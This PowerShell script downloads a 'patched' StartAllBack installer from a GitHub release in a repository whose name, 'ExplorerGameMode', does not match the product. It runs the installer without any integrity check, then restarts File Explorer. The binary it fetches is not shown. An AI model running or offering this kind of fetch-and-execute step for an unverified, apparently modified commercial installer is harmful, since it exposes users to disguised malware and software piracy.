# Configuration
$RepoOwner = "codyrainy-bit"
$RepoName = "ExplorerGameMode"
$TagName = "1.0" # Matches your release tag
$FileName = "StartAllBack_3.9.23_Setup.exe"

# URLs
$DownloadUrl = "https://github.com/$RepoOwner/$RepoName/releases/download/$TagName/$FileName"

# Create a temporary folder for the download
$TempDir = Join-Path $env:TEMP "StartAllBack_Patch_$([guid]::NewGuid().ToString().Substring(0,8))"
New-Item -ItemType Directory -Force -Path $TempDir | Out-Null

Write-Host "Downloading latest patched installer..." -ForegroundColor Cyan

try {
    # Download the file
    Invoke-WebRequest -Uri $DownloadUrl -OutFile (Join-Path $TempDir $FileName) -UseBasicParsing
    
    Write-Host "Download complete. Running installer..." -ForegroundColor Green
    
    # Run the installer and wait for it to finish
    $Process = Start-Process -FilePath (Join-Path $TempDir $FileName) -Wait -PassThru
    
    # Clean up the temp folder after installation
    Remove-Item -Recurse -Force $TempDir
    
    if ($Process.ExitCode -eq 0) {
        Write-Host "Installation completed successfully. Restarting File Explorer..." -ForegroundColor Green
        Stop-Process -Name explorer -Force -ErrorAction SilentlyContinue
        Start-Sleep -Seconds 1
        Start-Process -FilePath (Join-Path $env:WINDIR 'explorer.exe')
        Write-Host "File Explorer restarted." -ForegroundColor Green
    } else {
        Write-Host "Installation failed with exit code: $($Process.ExitCode)" -ForegroundColor Red
    }
} catch {
    Write-Error "Failed to download or run installer: $_"
    # Cleanup on error
    if (Test-Path $TempDir) { Remove-Item -Recurse -Force $TempDir }
}